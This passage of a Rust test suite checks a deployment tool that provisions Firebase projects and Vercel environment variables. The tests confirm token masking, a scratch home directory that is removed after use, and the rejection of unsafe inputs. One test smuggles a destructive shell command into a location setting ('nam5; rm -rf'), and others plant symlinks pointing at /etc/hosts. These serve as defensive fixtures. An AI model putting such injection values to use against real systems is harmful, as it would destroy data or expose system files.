                        return real_exec(&cmd, &opts).await;
                    }
                    let home = opts
                        .env
                        .iter()
                        .find(|(k, _)| k == "HOME")
                        .map(|(_, v)| v.as_str())
                        .unwrap_or("");
                    let cwd = opts.cwd.as_deref().unwrap_or("");
                    let mut cwd_files = HashMap::new();
                    for f in [
                        ".firebaserc",
                        ".env.local",
                        "firestore.rules",
                        "firebase.json",
                    ] {
                        cwd_files.insert(f.to_string(), Path::new(cwd).join(f).exists());
                    }
                    let home_there = Path::new(home).exists();
                    calls.lock().unwrap().push(FbCall {
                        cmd: cmd.clone(),
                        opts: opts.clone(),
                        home_there,
                        cwd_files,
                    });
                    answer(&cmd[1..])
                })
            }
        }),
        fetch: Arc::new({
            let fetched = Arc::clone(&fetched);
            let http = Arc::clone(&http);
            move |req| {
                let fetched = Arc::clone(&fetched);
                let http = Arc::clone(&http);
                Box::pin(async move {
                    fetched.lock().unwrap().push(Fetched {
                        url: req.url.clone(),
                        method: req.method.clone(),
                        auth: None,
                        redirect: req.redirect,
                        body: req.body.clone(),
                    });
                    Ok(http(&req))
                })
            }
        }),
        which: Arc::new(|bin, path| {
            if bin == "firebase" && path.is_some() {
                Some(FB_BIN.into())
            } else {
                Some(format!("/usr/bin/{bin}"))
            }
        }),
        remote: None,
        branch_remote: None,
        bundle: None,
    };
    FbWorld {
        calls,
        fetched,
        deps,
    }
}

#[tokio::test]
async fn firebase_process_token_in_env_alone_with_scratch_home_removed_after() {
    let w = fb_world(
        |_| fb_success(json!({ "projectId": "coin-a1b2c3" })),
        |_| resp(200, "{}"),
    );
    Shipper::new(fb_cfg(), w.deps)
        .firebase_project("coin-a1b2c3")
        .await
        .unwrap();
    let calls = w.calls.lock().unwrap();
    let c = &calls[0];
    assert_eq!(
        c.cmd,
        sv(&[
            FB_BIN,
            "projects:create",
            "coin-a1b2c3",
            "--display-name",
            "coin-a1b2c3",
            "--non-interactive",
            "--json",
        ])
    );
    assert!(!c.cmd.join(" ").contains(FB_TOKEN));
    assert_eq!(
        c.opts
            .base
            .as_ref()
            .unwrap()
            .iter()
            .map(|(k, _)| k.as_str())
            .collect::<Vec<_>>(),
        vec!["PATH"]
    );
    let env: HashMap<&str, &str> = c
        .opts
        .env
        .iter()
        .map(|(k, v)| (k.as_str(), v.as_str()))
        .collect();
    assert_eq!(env.get("FIREBASE_TOKEN").copied(), Some(FB_TOKEN));
    assert_eq!(env.get("NO_UPDATE_NOTIFIER").copied(), Some("1"));
    let home = env.get("HOME").copied().unwrap();
    let tmp = std::env::temp_dir().to_string_lossy().into_owned();
    assert!(
        home.starts_with(tmp.trim_end_matches('/'))
            || home.starts_with("/var/")
            || home.starts_with("/private/")
    );
    assert_eq!(
        env.get("XDG_CONFIG_HOME").copied(),
        Some(join(home, ".config").as_str())
    );
    assert_eq!(
        env.get("XDG_CACHE_HOME").copied(),
        Some(join(home, ".cache").as_str())
    );
    assert!(c.home_there);
    assert!(!Path::new(home).exists());
    let mut keys: Vec<&str> = env.keys().copied().collect();
    keys.sort();
    assert_eq!(
        keys,
        vec![
            "FIREBASE_TOKEN",
            "HOME",
            "NO_UPDATE_NOTIFIER",
            "XDG_CACHE_HOME",
            "XDG_CONFIG_HOME",
        ]
    );
}

#[tokio::test]
async fn firebase_failure_masks_token() {
    let w = fb_world(
        |_| {
            fb_failure(&format!(
                "Request failed with token {FB_TOKEN}: quota exceeded"
            ))
        },
        |_| resp(200, "{}"),
    );
    let err = Shipper::new(fb_cfg(), w.deps)
        .firebase_database("p")
        .await
        .unwrap_err();
    assert!(err.contains(
        "firebase firestore:databases:create: Request failed with token ***: quota exceeded"
    ));
    assert!(!err.contains(FB_TOKEN));
}

#[tokio::test]
async fn firebase_no_token_no_cli_or_bad_location_fails_and_ready_says_which() {
    let no_token = ship_config(&env_map(&[("VERCEL_TOKEN", "t")]), "mini");
    let w = fb_world(|_| fb_success(json!({})), |_| resp(200, "{}"));
    let err = Shipper::new(no_token.clone(), w.deps.clone())
        .firebase_project("p-a1b2c3")
        .await
        .unwrap_err();
    assert!(err.contains("add FIREBASE_TOKEN to mini's .env"));
    assert_eq!(
        Shipper::new(no_token, w.deps.clone())
            .ready("vercel+firebase")
            .as_deref(),
        Some("add FIREBASE_TOKEN to mini's .env")
    );
    let mut no_cli = w.deps.clone();
    no_cli.which = Arc::new(|b, _| (b == "vercel").then(|| "/usr/bin/vercel".into()));
    assert_eq!(
        Shipper::new(fb_cfg(), no_cli)
            .ready("vercel+firebase")
            .as_deref(),
        Some("the firebase CLI is not installed on mini")
    );
    assert_eq!(
        Shipper::new(fb_cfg(), w.deps.clone()).ready("vercel+firebase"),
        None
    );
    let bad_loc = ship_config(
        &env_map(&[
            ("VERCEL_TOKEN", "t"),
            ("FIREBASE_TOKEN", "x"),
            ("FIREBASE_LOCATION", "nam5; rm -rf"),
        ]),
        "mini",
    );
    assert_eq!(
        Shipper::new(bad_loc, w.deps.clone())
            .ready("vercel+firebase")
            .as_deref(),
        Some("FIREBASE_LOCATION nam5; rm -rf on mini is not a Firestore location id")
    );
    assert!(w.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn firebase_project_already_exists_counts_only_when_reachable() {
    let reach = fb_world(
        |a| {
            if a[0] == "projects:create" {
                fb_failure("Project already exists")
            } else {
                fb_success(json!([]))
            }
        },
        |_| resp(200, "{}"),
    );
    Shipper::new(fb_cfg(), reach.deps)
        .firebase_project("p-a1b2c3")
        .await
        .unwrap();
    assert_eq!(
        reach
            .calls
            .lock()
            .unwrap()
            .iter()
            .map(|c| c.cmd[1].as_str())
            .collect::<Vec<_>>(),
        vec!["projects:create", "apps:list"]
    );

    let other = fb_world(
        |a| {
            if a[0] == "projects:create" {
                fb_failure("Project already exists")
            } else {
                fb_failure("Permission denied")
            }
        },
        |_| resp(200, "{}"),
    );
    let err = Shipper::new(fb_cfg(), other.deps)
        .firebase_project("p-a1b2c3")
        .await
        .unwrap_err();
    assert!(err.contains("already exists"));
}

#[tokio::test]
async fn firebase_database_uses_configured_location_and_allows_existing() {
    let w = fb_world(
        |_| fb_failure("Database '(default)' already exists"),
        |_| resp(200, "{}"),
    );
    let eur = ship_config(
        &env_map(&[("FIREBASE_TOKEN", FB_TOKEN), ("FIREBASE_LOCATION", "eur3")]),
        "mini",
    );
    Shipper::new(eur, w.deps)
        .firebase_database("p-a1b2c3")
        .await
        .unwrap();
    assert_eq!(
        &w.calls.lock().unwrap()[0].cmd[1..7],
        &[
            "firestore:databases:create",
            "(default)",
            "--location",
            "eur3",
            "--project",
            "p-a1b2c3",
        ]
    );
}

#[tokio::test]
async fn firebase_app_reuses_by_name_or_creates() {
    let had = fb_world(
        |_| fb_success(json!([{ "appId": "1:9:web:9", "displayName": "coin" }])),
        |_| resp(200, "{}"),
    );
    assert_eq!(
        Shipper::new(fb_cfg(), had.deps)
            .firebase_app("p", "coin")
            .await
            .unwrap(),
        "1:9:web:9"
    );
    assert_eq!(had.calls.lock().unwrap().len(), 1);

    let none = fb_world(
        |a| {
            if a[0] == "apps:list" {
                fb_success(json!([]))
            } else {
                fb_success(json!({ "appId": "1:2:web:3", "displayName": "coin" }))
            }
        },
        |_| resp(200, "{}"),
    );
    assert_eq!(
        Shipper::new(fb_cfg(), none.deps)
            .firebase_app("p", "coin")
            .await
            .unwrap(),
        "1:2:web:3"
    );
    assert_eq!(
        &none.calls.lock().unwrap()[1].cmd[1..6],
        &["apps:create", "WEB", "coin", "--project", "p"]
    );
}

#[tokio::test]
async fn firebase_env_upserts_vite_and_next_public_vars_in_scope() {
    let config = json!({
        "projectId": "p",
        "appId": "1:2:web:3",
        "apiKey": "AIza",
        "authDomain": "p.firebaseapp.com",
    });
    let c1 = config.clone();
    let w = fb_world(
        move |_| fb_success(json!({ "fileName": "firebase-js-config.json", "sdkConfig": c1 })),
        |_| resp(201, &json!({ "created": [], "failed": [] }).to_string()),
    );
    Shipper::new(fb_cfg(), w.deps)
        .firebase_env("p", "1:2:web:3", "coin")
        .await
        .unwrap();
    {
        let fetched = w.fetched.lock().unwrap();
        assert_eq!(
            fetched[0].url,
            "https://api.vercel.com/v10/projects/coin/env?upsert=true&slug=eric-team"
        );
        let body_str = fetched[0].body.as_deref().unwrap();
        let body: Vec<Value> = serde_json::from_str(body_str).unwrap();
        assert!(body.contains(&json!({
            "key": "VITE_FIREBASE_API_KEY",
            "value": "AIza",
            "type": "plain",
            "target": ["production", "preview", "development"],
        })));
        assert!(body.contains(&json!({
            "key": "NEXT_PUBLIC_FIREBASE_PROJECT_ID",
            "value": "p",
            "type": "plain",
            "target": ["production", "preview", "development"],
        })));
        assert!(!body_str.contains(FB_TOKEN));
    }

    let mut wrong = config.clone();
    wrong["projectId"] = json!("someone-else");
    let other = fb_world(
        move |_| fb_success(json!({ "sdkConfig": wrong })),
        |_| resp(200, "{}"),
    );
    let err = Shipper::new(fb_cfg(), other.deps)
        .firebase_env("p", "1:2:web:3", "coin")
        .await
        .unwrap_err();
    assert!(err.contains("did not answer the config of a web app in p"));

    let c2 = config.clone();
    let refused = fb_world(
        move |_| fb_success(json!({ "sdkConfig": c2 })),
        |_| resp(201, &json!({ "failed": [{ "error": "x" }] }).to_string()),
    );
    let err2 = Shipper::new(fb_cfg(), refused.deps)
        .firebase_env("p", "1:2:web:3", "coin")
        .await
        .unwrap_err();
    assert!(err2.contains("refused 1 of the Firebase config's env"));
}

async fn fb_seed_with(files: &[(&str, &str)], links: &[(&str, &str)]) -> tempfile::TempDir {
    let dir = tempfile::tempdir().unwrap();
    let dir_s = dir.path().to_string_lossy().into_owned();
    run_git(&dir_s, &["init", "-q", "-b", "main"]).await;
    for (rel, text) in files {
        std::fs::write(dir.path().join(rel), text).unwrap();
    }
    for (rel, to) in links {
        symlink(to, dir.path().join(rel)).unwrap();
    }
    run_git(&dir_s, &["add", "-A", "-f"]).await;
    run_git(&dir_s, &["commit", "-qm", "seed"]).await;
    dir
}

#[tokio::test]
async fn firebase_deploy_deploys_rules_from_clean_clone_without_firebaserc_or_env() {
    let good_json = json!({ "firestore": { "rules": "firestore.rules" } }).to_string();
    let dir = fb_seed_with(
        &[
            ("firebase.json", &good_json),
            ("firestore.rules", "rules_version = '2';"),
            (".firebaserc", r#"{"projects":{"default":"someone-elses"}}"#),
            (".env.local", "SECRET=1"),
        ],
        &[],
    )
    .await;
    let w = fb_world(|_| fb_success(json!({})), |_| resp(200, "{}"));
    Shipper::new(fb_cfg(), w.deps)
        .firebase_deploy(
            ShipSource::SeedPath(dir.path().to_str().unwrap()),
            "p-a1b2c3",
        )
        .await
        .unwrap();
    let calls = w.calls.lock().unwrap();
    let c = &calls[0];
    assert_eq!(
        &c.cmd[1..],
        &[
            "deploy",
            "--only",
            "firestore",
            "--project",
            "p-a1b2c3",
            "--non-interactive",
            "--json",
        ]
    );
    assert_eq!(c.cwd_files.get(".firebaserc"), Some(&false));
    assert_eq!(c.cwd_files.get(".env.local"), Some(&false));
    assert_eq!(c.cwd_files.get("firestore.rules"), Some(&true));
    assert_eq!(c.cwd_files.get("firebase.json"), Some(&true));
    assert!(!Path::new(c.opts.cwd.as_deref().unwrap()).exists());
}

#[tokio::test]
async fn firebase_deploy_refuses_extra_products_symlinks_or_missing_rules() {
    let good_json = json!({ "firestore": { "rules": "firestore.rules" } }).to_string();
    let bad_json =
        json!({ "firestore": { "rules": "firestore.rules" }, "hosting": { "public": "dist" } })
            .to_string();
    let w = fb_world(|_| fb_success(json!({})), |_| resp(200, "{}"));
    let s = Shipper::new(fb_cfg(), w.deps);

    let d1 = fb_seed_with(
        &[
            ("firebase.json", &bad_json),
            ("firestore.rules", "rules_version = '2';"),
        ],
        &[],
    )
    .await;
    assert!(
        s.firebase_deploy(ShipSource::SeedPath(d1.path().to_str().unwrap()), "p")
            .await
            .unwrap_err()
            .contains("firebase.json holds hosting")
    );

    let d2 = fb_seed_with(
        &[("firebase.json", &good_json)],
        &[("firestore.rules", "/etc/hosts")],
    )
    .await;
    assert!(
        s.firebase_deploy(ShipSource::SeedPath(d2.path().to_str().unwrap()), "p")
            .await
            .unwrap_err()
            .contains("symlink")
    );

    let d3 = fb_seed_with(
        &[
            ("firebase.json", &good_json),
            ("firestore.rules", "rules_version = '2';"),
        ],
        &[("notes.md", "/etc/hosts")],
    )
    .await;
    assert!(
        s.firebase_deploy(ShipSource::SeedPath(d3.path().to_str().unwrap()), "p")
            .await
            .unwrap_err()
            .contains("notes.md is a symlink out of the repo")
    );

    let d4 = fb_seed_with(&[("firebase.json", &good_json)], &[]).await;
    assert!(
        s.firebase_deploy(ShipSource::SeedPath(d4.path().to_str().unwrap()), "p")
            .await
            .unwrap_err()
            .contains("names firestore.rules, which is not in the repo")
    );

    assert!(w.calls.lock().unwrap().is_empty());
}
